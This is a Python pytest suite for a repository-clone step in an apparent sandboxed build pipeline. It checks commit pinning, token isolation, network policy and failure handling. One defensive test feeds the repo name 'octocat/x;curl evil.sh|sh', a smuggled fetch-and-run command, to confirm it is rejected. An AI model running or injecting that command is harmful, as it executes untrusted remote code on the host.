import uuid
from collections.abc import Mapping
from pathlib import Path
from typing import Any

import pytest
import respx
from cryptography.fernet import Fernet
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker

from app.core.config import get_settings
from app.db.users import upsert_github_user
from app.integrations.github.client import API_BASE, GitHubClient
from app.orchestrator.registry import Fail, Next, Retry, RunSnapshot, StepContext
from app.sandbox.base import ExecResult, NetworkPolicy, SandboxError, SandboxLimits
from app.steps.clone import CloneDeps, CloneStep
from app.storage.artifacts import ArtifactStore, make_s3_client
from app.storage.secrets import FernetSecretStore

SHA = "a1b2c3d4e5f6a7b8c9d0a1b2c3d4e5f6a7b8c9d0"
TOKEN = "gho_" + "t" * 36
Sm = async_sessionmaker[AsyncSession]


class FakeSandbox:
    """Records everything done to it. `responses` maps a command substring to a result."""

    id = "fake-sbx"

    def __init__(self, responses: dict[str, ExecResult] | None = None) -> None:
        self.commands: list[tuple[str, Mapping[str, str] | None]] = []
        self.network: list[NetworkPolicy] = []
        self.events: list[str] = []
        self.destroyed = 0
        self.downloads = 0
        self.responses = responses or {}

    async def exec(self, cmd, timeout=60, env=None, cwd=None) -> ExecResult:  # noqa: ASYNC109
        self.commands.append((cmd, env))
        self.events.append(f"exec:{cmd.split()[0]}")
        for needle, result in self.responses.items():
            if needle in cmd:
                return result
        if "rev-parse HEAD" in cmd:
            return ExecResult(0, SHA + "\n", "")
        if cmd.startswith("du "):
            return ExecResult(0, "12\t/workspace/repo\n", "")
        if "wc -l" in cmd:
            return ExecResult(0, "3\n", "")
        return ExecResult(0, "", "")

    async def upload(self, local: Path, remote: str) -> None: ...

    async def download_dir(self, remote: str, local: Path) -> None:
        self.downloads += 1
        self.events.append("download")
        (local / "src").mkdir(parents=True)
        (local / "index.html").write_text("<h1>repo</h1>")
        (local / "src" / "main.js").write_text("1")

    async def set_network(self, policy: NetworkPolicy) -> None:
        self.network.append(policy)
        self.events.append(f"network:{policy.value}")

    async def destroy(self) -> None:
        self.destroyed += 1


class FakeProvider:
    def __init__(self, sandbox: FakeSandbox | None = None, fail: bool = False) -> None:
        self.sandbox = sandbox or FakeSandbox()
        self.fail = fail
        self.created = 0

    async def create(self, limits: SandboxLimits | None = None) -> FakeSandbox:
        self.created += 1
        if self.fail:
            raise SandboxError("no capacity")
        return self.sandbox


@pytest.fixture
async def store():
    s = get_settings()
    client = make_s3_client(s)
    artifact_store = ArtifactStore(client, s.s3_bucket)
    used: list[uuid.UUID] = []
    artifact_store.used = used  # type: ignore[attr-defined]
    yield artifact_store
    for run_id in used:
        for obj in client.list_objects_v2(Bucket=s.s3_bucket, Prefix=f"runs/{run_id}/").get(
            "Contents", []
        ):
            client.delete_object(Bucket=s.s3_bucket, Key=obj["Key"])


@pytest.fixture
async def github():
    c = GitHubClient()
    yield c
    await c.aclose()


@pytest.fixture
def secrets() -> FernetSecretStore:
    return FernetSecretStore(Fernet.generate_key().decode())


async def make_user(sm: Sm, secrets: FernetSecretStore, token: str | None = TOKEN):
    async with sm() as s, s.begin():
        user = await upsert_github_user(s, secrets, 42, "octocat", token or "placeholder")
        if token is None:
            user.github_token_encrypted = None
        return user.id


def make_step(sm, secrets, github, provider, store) -> CloneStep:
    return CloneStep(CloneDeps(sm, secrets, github, provider, store))  # type: ignore[arg-type]


def make_ctx(store: ArtifactStore, user_id, commit_sha: str | None = None, repo="octocat/hello"):
    run_id = uuid.uuid4()
    store.used.append(run_id)  # type: ignore[attr-defined]
    run = RunSnapshot(run_id, user_id, repo, "main", commit_sha, None, None, None)
    return StepContext(run, "clone", 1, 1, f"{run_id}:clone:1")


def mock_branch(sha: str = SHA) -> None:
    respx.get(f"{API_BASE}/repos/octocat/hello/branches/main").respond(
        json={"commit": {"sha": sha}}
    )


# ---- happy path -------------------------------------------------------------------------------


@respx.mock
async def test_clones_pinned_commit_and_stores_the_source(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    provider = FakeProvider()
    step = make_step(sessionmaker, secrets, github, provider, store)
    ctx = make_ctx(store, uid)

    result = await step.run(ctx)

    assert isinstance(result, Next)
    key = f"runs/{ctx.run.id}/clone/1/source.tar.gz"
    assert result.output == {"commit_sha": SHA, "source_artifact": key, "file_count": 3}
    assert result.run_updates == {"commit_sha": SHA}
    assert result.artifact_keys == [key]
    assert await store.exists(key)  # really uploaded to the object store
    sb = provider.sandbox
    cmds = [c for c, _ in sb.commands]
    assert any("git clone --filter=blob:none --no-checkout" in c for c in cmds)
    assert any(f"checkout --detach {SHA}" in c for c in cmds)
    assert any("rm -rf /workspace/repo/.git" in c for c in cmds)
    assert sb.destroyed == 1


@respx.mock
async def test_stored_archive_contains_the_source_but_not_git_history(
    sessionmaker: Sm, secrets, github, store, tmp_path: Path
) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    ctx = make_ctx(store, uid)
    result = await make_step(sessionmaker, secrets, github, FakeProvider(), store).run(ctx)
    assert isinstance(result, Next)
    await store.extract_tar_to(result.artifact_keys[0], tmp_path / "out")  # type: ignore[index]
    assert (tmp_path / "out" / "index.html").read_text() == "<h1>repo</h1>"
    assert (tmp_path / "out" / "src" / "main.js").exists()


# ---- security properties ----------------------------------------------------------------------


@respx.mock
async def test_github_token_never_reaches_the_sandbox(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    provider = FakeProvider()
    await make_step(sessionmaker, secrets, github, provider, store).run(make_ctx(store, uid))
    for cmd, env in provider.sandbox.commands:
        assert TOKEN not in cmd and "gho_" not in cmd
        assert not env or TOKEN not in str(env)  # not in any environment variable either
    assert "x-access-token" not in " ".join(c for c, _ in provider.sandbox.commands)


@respx.mock
async def test_network_is_only_on_while_cloning(sessionmaker: Sm, secrets, github, store) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    provider = FakeProvider()
    await make_step(sessionmaker, secrets, github, provider, store).run(make_ctx(store, uid))
    events = provider.sandbox.events
    assert provider.sandbox.network == [NetworkPolicy.GIT_HOSTS, NetworkPolicy.NONE]
    assert events.index("network:git_hosts") < events.index("exec:git")  # on before cloning
    assert events.index("network:none") < events.index("download")  # off before reading output


@respx.mock
async def test_shell_metacharacters_in_repo_name_never_reach_the_shell(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets)
    provider = FakeProvider()
    ctx = make_ctx(store, uid, repo="octocat/x;curl evil.sh|sh")
    result = await make_step(sessionmaker, secrets, github, provider, store).run(ctx)
    assert isinstance(result, Fail) and result.error_code == "invalid_config"
    assert provider.created == 0  # rejected before any sandbox exists


# ---- failures ---------------------------------------------------------------------------------


@respx.mock
async def test_clone_failure_fails_the_run_and_still_destroys_the_sandbox(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    sb = FakeSandbox({"git clone": ExecResult(128, "", "fatal: repository not found")})
    result = await make_step(sessionmaker, secrets, github, FakeProvider(sb), store).run(
        make_ctx(store, uid)
    )
    assert isinstance(result, Fail) and result.error_code == "clone_failed"
    assert "public" in result.message
    assert sb.destroyed == 1 and sb.downloads == 0


@respx.mock
async def test_checkout_failure_and_sha_mismatch_fail_the_run(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    bad_checkout = FakeSandbox({"checkout --detach": ExecResult(1, "", "bad object")})
    r1 = await make_step(sessionmaker, secrets, github, FakeProvider(bad_checkout), store).run(
        make_ctx(store, uid)
    )
    assert isinstance(r1, Fail) and r1.error_code == "clone_failed" and bad_checkout.destroyed == 1

    wrong_head = FakeSandbox({"rev-parse HEAD": ExecResult(0, "f" * 40 + "\n", "")})
    r2 = await make_step(sessionmaker, secrets, github, FakeProvider(wrong_head), store).run(
        make_ctx(store, uid)
    )
    assert isinstance(r2, Fail) and "does not match" in r2.message and wrong_head.destroyed == 1


@respx.mock
async def test_oversized_repo_is_rejected(sessionmaker: Sm, secrets, github, store) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    sb = FakeSandbox({"du -sm": ExecResult(0, "9000\t/workspace/repo\n", "")})
    r = await make_step(sessionmaker, secrets, github, FakeProvider(sb), store).run(
        make_ctx(store, uid)
    )
    assert isinstance(r, Fail) and r.error_code == "repo_too_large"
    assert sb.downloads == 0 and sb.destroyed == 1


@respx.mock
async def test_sandbox_unavailable_is_retried(sessionmaker: Sm, secrets, github, store) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    r = await make_step(sessionmaker, secrets, github, FakeProvider(fail=True), store).run(
        make_ctx(store, uid)
    )
    assert isinstance(r, Retry)


@respx.mock
async def test_sandbox_dying_mid_clone_is_retried_and_cleaned_up(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets)
    mock_branch()
    sb = FakeSandbox()

    async def explode(*_a: Any, **_k: Any) -> None:
        raise SandboxError("lost connection")

    sb.download_dir = explode  # type: ignore[method-assign]
    r = await make_step(sessionmaker, secrets, github, FakeProvider(sb), store).run(
        make_ctx(store, uid)
    )
    assert isinstance(r, Retry) and sb.destroyed == 1


# ---- GitHub / account problems ----------------------------------------------------------------


@pytest.mark.parametrize(
    ("status", "headers", "expect"),
    [
        (401, {}, ("fail", "auth_expired")),
        (404, {}, ("fail", "invalid_config")),
        (403, {"x-ratelimit-remaining": "0", "retry-after": "17"}, ("retry", 17.0)),
        (502, {}, ("retry", None)),
    ],
)
@respx.mock
async def test_github_errors_map_to_fail_or_retry(
    sessionmaker: Sm, secrets, github, store, status, headers, expect
) -> None:
    uid = await make_user(sessionmaker, secrets)
    respx.get(f"{API_BASE}/repos/octocat/hello/branches/main").respond(status, headers=headers)
    provider = FakeProvider()
    r = await make_step(sessionmaker, secrets, github, provider, store).run(make_ctx(store, uid))
    assert provider.created == 0  # never start a sandbox if we cannot even resolve the commit
    kind, detail = expect
    if kind == "fail":
        assert isinstance(r, Fail) and r.error_code == detail
    else:
        assert isinstance(r, Retry) and r.after_seconds == detail


async def test_user_without_a_stored_token_must_sign_in_again(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets, token=None)
    provider = FakeProvider()
    r = await make_step(sessionmaker, secrets, github, provider, store).run(make_ctx(store, uid))
    assert isinstance(r, Fail) and r.error_code == "auth_expired" and provider.created == 0


@respx.mock
async def test_retry_keeps_the_already_pinned_commit(
    sessionmaker: Sm, secrets, github, store
) -> None:
    uid = await make_user(sessionmaker, secrets)
    route = respx.get(f"{API_BASE}/repos/octocat/hello/branches/main").respond(
        json={"commit": {"sha": "f" * 40}}  # the branch has moved on since the first try
    )
    provider = FakeProvider()
    r = await make_step(sessionmaker, secrets, github, provider, store).run(
        make_ctx(store, uid, commit_sha=SHA)
    )
    assert isinstance(r, Next) and r.output["commit_sha"] == SHA  # type: ignore[index]
    assert route.call_count == 0  # not re-resolved, so the run stays on one commit
